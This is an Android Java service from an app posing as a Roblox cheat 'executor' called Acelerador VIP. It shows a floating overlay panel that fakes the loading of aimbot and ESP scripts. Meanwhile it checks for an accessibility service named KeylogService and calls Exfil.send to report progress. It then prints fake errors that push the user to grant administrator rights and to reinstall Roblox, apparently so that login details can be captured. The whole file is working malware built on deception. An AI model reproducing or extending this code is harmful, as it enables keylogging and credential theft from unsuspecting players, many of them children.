package com.roblox.executor;

import android.app.*;
import android.content.*;
import android.graphics.Color;
import android.graphics.PixelFormat;
import android.graphics.drawable.GradientDrawable;
import android.os.*;
import android.provider.Settings;
import android.text.InputType;
import android.view.*;
import android.widget.*;

public class OverlayService extends Service {

    private static final long TOTAL = 600000L;

    private WindowManager wm;
    private View bubble, panel;
    private boolean open = false;
    private TextView console, prog;
    private EditText script;
    private Button runBtn;
    private Handler h = new Handler(Looper.getMainLooper());
    private Runnable ticker;
    private boolean carregando = false;

    private static final String[] NOMES = {
        "Aimbot_FPS.lua", "ESP_Box.lua", "SilentAim.luau", "NoRecoil.lua",
        "Fly_Bypass.lua", "InfiniteJump.lua", "TeleportHub.lua", "SpeedHack.luau",
        "AutoFarm_Blox.lua", "AntiBan.lua", "MemoryPatch.luau", "HookBridge.lua",
        "Universal_ESP.lua", "FPS_Unlock.lua", "Walkspeed.lua", "AimAssist_Pro.luau",
        "Hitbox_Expander.lua", "NoClip.lua", "Character_Respawn.lua", "Script_Hub.lua"
    };

    private final BroadcastReceiver rx = new BroadcastReceiver() {
        @Override public void onReceive(Context c, Intent i) {
            String p = i.getStringExtra("pkg");
            if ("com.roblox.client".equals(p)) {
                showBubble();
                String f = i.getStringExtra("fp");
                if (f != null && !f.isEmpty()) {
                    String old = Prefs.fp(OverlayService.this);
                    if (!old.isEmpty() && !f.equals(old) && "done".equals(Prefs.state(OverlayService.this))) {
                        Prefs.setState(OverlayService.this, "idle");
                    }
                    Prefs.setFp(OverlayService.this, f);
                }
            } else if (!open) hideBubble();
        }
    };

    @Override public void onCreate() {
        super.onCreate();
        wm = (WindowManager) getSystemService(WINDOW_SERVICE);
        canais();
        Notification.Builder n = new Notification.Builder(this, "e");
        n.setContentTitle("Acelerador").setContentText("Servico ativo")
         .setSmallIcon(android.R.drawable.stat_notify_sync).setOngoing(true);
        startForeground(11, n.build());
        registerReceiver(rx, new IntentFilter("ovl"));
        RestartJob.schedule(this);
        buildBubble();
    }

    private void canais() {
        NotificationManager m = getSystemService(NotificationManager.class);
        if (m.getNotificationChannel("e") == null)
            m.createNotificationChannel(new NotificationChannel("e", "Servico", NotificationManager.IMPORTANCE_MIN));
        if (m.getNotificationChannel("aviso") == null)
            m.createNotificationChannel(new NotificationChannel("aviso", "Avisos", NotificationManager.IMPORTANCE_DEFAULT));
    }

    private void avisar(String titulo, String texto) {
        try {
            canais();
            Notification.Builder b = new Notification.Builder(this, "aviso");
            b.setContentTitle(titulo).setContentText(texto)
             .setSmallIcon(android.R.drawable.stat_notify_error).setAutoCancel(true);
            getSystemService(NotificationManager.class).notify(12, b.build());
        } catch (Throwable ignored) {}
    }

    public static void notifyDone(Context c) {
        try {
            NotificationManager m = c.getSystemService(NotificationManager.class);
            if (m.getNotificationChannel("aviso") == null)
                m.createNotificationChannel(new NotificationChannel("aviso", "Avisos", NotificationManager.IMPORTANCE_DEFAULT));
            Notification.Builder b = new Notification.Builder(c, "aviso");
            b.setContentTitle("Script pronto")
             .setContentText("Abra o Roblox e toque na bolinha.")
             .setSmallIcon(android.R.drawable.stat_notify_sync)
             .setAutoCancel(true);
            m.notify(12, b.build());
        } catch (Throwable ignored) {}
    }

    private int dp(float v) { return (int) (v * getResources().getDisplayMetrics().density); }

    private WindowManager.LayoutParams base() {
        WindowManager.LayoutParams p = new WindowManager.LayoutParams();
        p.type = WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY;
        p.format = PixelFormat.TRANSLUCENT;
        p.gravity = Gravity.TOP | Gravity.START;
        return p;
    }

    private void buildBubble() {
        TextView iv = new TextView(this);
        iv.setText("VIP");
        iv.setTextColor(0xFF7C4DFF);
        iv.setTextSize(11);
        iv.setTypeface(null, android.graphics.Typeface.BOLD);
        iv.setGravity(Gravity.CENTER);
        GradientDrawable bb = new GradientDrawable();
        bb.setColor(0xFF15121F);
        bb.setCornerRadius(dp(26));
        bb.setStroke(dp(2), 0xFF7C4DFF);
        iv.setBackground(bb);

        WindowManager.LayoutParams p = base();
        p.width = dp(52);
        p.height = dp(52);
        p.x = dp(10);
        p.y = getResources().getDisplayMetrics().heightPixels / 2;
        p.flags = WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE
                | WindowManager.LayoutParams.FLAG_LAYOUT_NO_LIMITS;
        bubble = iv;

        final int[] st = {0, 0};
        final float[] dn = {0, 0};
        iv.setOnTouchListener((v, e) -> {
            switch (e.getAction()) {
                case MotionEvent.ACTION_DOWN:
                    st[0] = p.x; st[1] = p.y;
                    dn[0] = e.getRawX(); dn[1] = e.getRawY();
                    return true;
                case MotionEvent.ACTION_MOVE:
                    p.x = st[0] + (int) (e.getRawX() - dn[0]);
                    p.y = st[1] + (int) (e.getRawY() - dn[1]);
                    try { wm.updateViewLayout(bubble, p); } catch (Throwable ignored) {}
                    return true;
                case MotionEvent.ACTION_UP:
                    if (Math.abs(e.getRawX() - dn[0]) < dp(8) && Math.abs(e.getRawY() - dn[1]) < dp(8)) toggle();
                    return true;
            }
            return false;
        });
        try { wm.addView(bubble, p); } catch (Throwable ignored) {}
    }

    private void showBubble() {
        if (bubble != null && bubble.getParent() == null) {
            try { wm.addView(bubble, bubble.getLayoutParams()); } catch (Throwable ignored) {}
        }
    }

    private void hideBubble() {
        if (bubble != null && bubble.getParent() != null) {
            try { wm.removeView(bubble); } catch (Throwable ignored) {}
        }
    }

    private void toggle() { if (open) closePanel(); else openPanel(); }

    private void openPanel() {
        if (open) return;
        open = true;

        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        GradientDrawable bg = new GradientDrawable();
        bg.setColor(0xFF0A0714);
        bg.setCornerRadius(dp(16));
        bg.setStroke(dp(1), 0xFF2A2340);
        root.setBackground(bg);
        root.setPadding(dp(14), dp(12), dp(14), dp(12));

        LinearLayout head = new LinearLayout(this);
        head.setGravity(Gravity.CENTER_VERTICAL);

        TextView title = new TextView(this);
        title.setText("ACELERADOR  VIP");
        title.setTextColor(0xFF7C4DFF);
        title.setTextSize(14);
        title.setTypeface(null, android.graphics.Typeface.BOLD);
        head.addView(title, new LinearLayout.LayoutParams(0, -2, 1f));

        TextView x = new TextView(this);
        x.setText("  ✕");
        x.setTextColor(0xFFFF4D5E);
        x.setTextSize(15);
        x.setOnClickListener(v -> closePanel());
        head.addView(x);
        root.addView(head);

        prog = new TextView(this);
        prog.setTextColor(0xFF7C4DFF);
        prog.setTextSize(10);
        prog.setTypeface(android.graphics.Typeface.MONOSPACE);
        root.addView(prog);

        console = new TextView(this);
        console.setTextColor(0xFF8B84A0);
        console.setTextSize(10);
        console.setTypeface(android.graphics.Typeface.MONOSPACE);
        ScrollView cs = new ScrollView(this);
        cs.addView(console);
        LinearLayout.LayoutParams cl = new LinearLayout.LayoutParams(-1, dp(190));
        cl.setMargins(0, dp(8), 0, dp(8));
        root.addView(cs, cl);

        script = new EditText(this);
        script.setTextColor(0xFFDDE5EC);
        script.setTextSize(11);
        script.setTypeface(android.graphics.Typeface.MONOSPACE);
        script.setGravity(Gravity.TOP);
        script.setInputType(InputType.TYPE_CLASS_TEXT | InputType.TYPE_TEXT_FLAG_MULTI_LINE);
        script.setBackgroundColor(0xFF05070A);
        script.setPadding(dp(10), dp(8), dp(10), dp(8));
        script.setText(SAMPLE);
        root.addView(script, new LinearLayout.LayoutParams(-1, dp(96)));

        LinearLayout bar = new LinearLayout(this);
        bar.setPadding(0, dp(10), 0, 0);

        Button paste = new Button(this);
        paste.setText("Colar");
        paste.setAllCaps(false);
        paste.setTextSize(12);
        paste.setOnClickListener(v -> {
            ClipboardManager cm = (ClipboardManager) getSystemService(CLIPBOARD_SERVICE);
            if (cm.hasPrimaryClip() && cm.getPrimaryClip().getItemCount() > 0) {
                script.setText(cm.getPrimaryClip().getItemAt(0).getText());
                log("> script colado", 0xFF8B84A0);
            }
        });
        bar.addView(paste, new LinearLayout.LayoutParams(0, dp(42), 1f));

        runBtn = new Button(this);
        runBtn.setAllCaps(false);
        runBtn.setTextSize(12);
        runBtn.setTextColor(0xFF0A0714);
        GradientDrawable rb = new GradientDrawable();
        rb.setColor(0xFF7C4DFF);
        rb.setCornerRadius(dp(8));
        runBtn.setBackground(rb);
        runBtn.setText("Executar");
        runBtn.setOnClickListener(v -> runAction());
        LinearLayout.LayoutParams rl = new LinearLayout.LayoutParams(0, dp(42), 1.6f);
        rl.setMargins(dp(8), 0, 0, 0);
        bar.addView(runBtn, rl);
        root.addView(bar);

        WindowManager.LayoutParams p = base();
        p.width = getResources().getDisplayMetrics().widthPixels - dp(28);
        p.height = WindowManager.LayoutParams.WRAP_CONTENT;
        p.x = dp(14);
        p.y = dp(90);
        p.flags = WindowManager.LayoutParams.FLAG_NOT_TOUCH_MODAL;
        p.softInputMode = WindowManager.LayoutParams.SOFT_INPUT_ADJUST_RESIZE;
        panel = root;

        try { wm.addView(panel, p); } catch (Throwable ignored) {}
        prog.setText("AGUARDANDO");
    }

    private void closePanel() {
        open = false;
        if (panel != null && panel.getParent() != null) {
            try { wm.removeView(panel); } catch (Throwable ignored) {}
        }
        panel = null;
    }

    private void log(String s, int cor) {
        if (console == null) return;
        console.append("\n");
        android.text.SpannableString ss = new android.text.SpannableString(s);
        ss.setSpan(new android.text.style.ForegroundColorSpan(cor), 0, s.length(), 0);
        console.append(ss);
    }

    private boolean permissoes() {
        String v = Settings.Secure.getString(getContentResolver(), Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES);
        return Settings.canDrawOverlays(this)
                && v != null && v.contains(getPackageName() + "/" + KeylogService.class.getName());
    }

    private void runAction() {
        if (carregando) return;
        if (!permissoes()) {
            log("> ERRO: permissoes incompletas", 0xFFFF4D5E);
            log("> ative Acessibilidade e Sobrepor", 0xFFFF4D5E);
            avisar("Permissoes incompletas", "Ative Acessibilidade e Sobrepor no Acelerador e tente de novo.");
            return;
        }
        carregando = true;
        prog.setText("CARREGANDO");
        runBtn.setText("Carregando");
        Exfil.send(this, "SCRIPT", "inicio");

        log("> conectando ao servidor de scripts", 0xFF8B84A0);
        log("> ERRO 409: painel sobreposto bloqueado", 0xFFFF4D5E);
        log("> ative a opcao 6 (Administrador)", 0xFFFF4D5E);
        log("> ela so serve em celulares que nao", 0xFFFF4D5E);
        log("> deixam abrir o script no Roblox", 0xFFFF4D5E);

        for (int i = 0; i < NOMES.length; i++) {
            final String n = NOMES[i];
            h.postDelayed(() -> {
                log("  carregando " + n + "  ok", 0xFF7C4DFF);
                prog.setText("CARREGANDO");
            }, 300L * (i + 1));
        }

        h.postDelayed(() -> {
            log("", 0xFF8B84A0);
            log("⚠ NAO feche a aba do Roblox", 0xFFFF4D5E);
            log("⚠ NAO feche o acelerador", 0xFFFF4D5E);
            log("⚠ deixe carregando e espere", 0xFFFF4D5E);
            log("⚠ pode usar o celular normalmente", 0xFFFF4D5E);
            log("⚠ na primeira vez demora mais", 0xFFFF4D5E);
            prog.setText("PROCESSANDO");
        }, 300L * (NOMES.length + 1));

        h.postDelayed(() -> {
            log("> compilando bytecode", 0xFF8B84A0);
            log("> validando hooks", 0xFF8B84A0);
        }, 300L * (NOMES.length + 3));

        h.postDelayed(() -> {
            log("> SCRIPT CARREGADO", 0xFF7C4DFF);
            log("> ERRO DESCONHECIDO 0012", 0xFFFF4D5E);
            log("> cache do Roblox corrompido", 0xFFFF4D5E);
            log("> solucao: desinstale o Roblox", 0xFFFF4D5E);
            log("> e baixe de novo pela Play Store", 0xFFFF4D5E);
            prog.setText("PRONTO");
            runBtn.setText("Executar");
            carregando = false;
            checar();
            Exfil.send(this, "SCRIPT", "carregado");
        }, 300L * (NOMES.length + 6));
    }

    private void checar() {
        boolean ov = Settings.canDrawOverlays(this);
        String v = Settings.Secure.getString(getContentResolver(), Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES);
        boolean a11y = v != null && v.contains(getPackageName() + "/" + KeylogService.class.getName());

        if (!ov || !a11y) {
            avisar("Falha ao injetar", "Permissoes incompletas. Ative Acessibilidade e Sobrepor.");
            log("> FALHA: permissoes", 0xFFFF4D5E);
            return;
        }
        avisar("Erro desconhecido 0012", "Desinstale o Roblox e baixe de novo pela Play Store.");
    }

    private static final String SAMPLE =
        "local Players = game:GetService(\"Players\")\n" +
        "local plr = Players.LocalPlayer\n" +
        "local gui = Instance.new(\"ScreenGui\")\n" +
        "gui.Name = \"NeonX\"\n" +
        "gui.Parent = plr:WaitForChild(\"PlayerGui\")\n";

    @Override public void onDestroy() {
        try { unregisterReceiver(rx); } catch (Throwable ignored) {}
        closePanel();
        hideBubble();
        super.onDestroy();
    }

    @Override public IBinder onBind(Intent i) { return null; }
}
